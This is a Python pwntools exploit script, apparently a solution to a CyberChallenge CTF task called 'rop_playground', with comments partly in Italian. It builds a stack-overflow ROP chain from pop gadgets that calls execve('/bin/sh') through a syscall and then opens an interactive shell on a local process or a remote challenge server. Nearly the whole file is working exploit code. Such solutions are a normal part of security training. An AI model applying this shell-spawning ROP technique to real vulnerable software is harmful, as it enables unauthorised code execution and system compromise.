#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template rop_playground
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'rop_playground')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote("cyberchallenge.diag.uniroma1.it", 5011)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x400000)
# SHSTK:      Enabled
# IBT:        Enabled
# Stripped:   No

''' Abbiamo tutti i gadget easy
0x000000000040117e : pop rax ; ret
0x0000000000401182 : pop rdi ; ret
0x0000000000401184 : pop rsi ; ret
0x0000000000401180 : pop rdx ; ret
'''

pop_rax = 0x000000000040117e
pop_rdi = 0x0000000000401182
pop_rsi = 0x0000000000401184
pop_rdx = 0x0000000000401180
binsh = 0x404078
syscall = 0x0000000000401186    # Trovato con 'ROPgadget --binary rop_playground | grep "syscall"'

payload = flat(
    b"A"*32 + b"A"*8,
    pop_rax, 0x3b,
    pop_rdi, binsh,
    pop_rsi, 0x0,
    pop_rdx, 0x0,
    syscall
)

io = start()

print(io.recvuntil(b"> ").decode())
io.sendline(payload)

io.interactive()

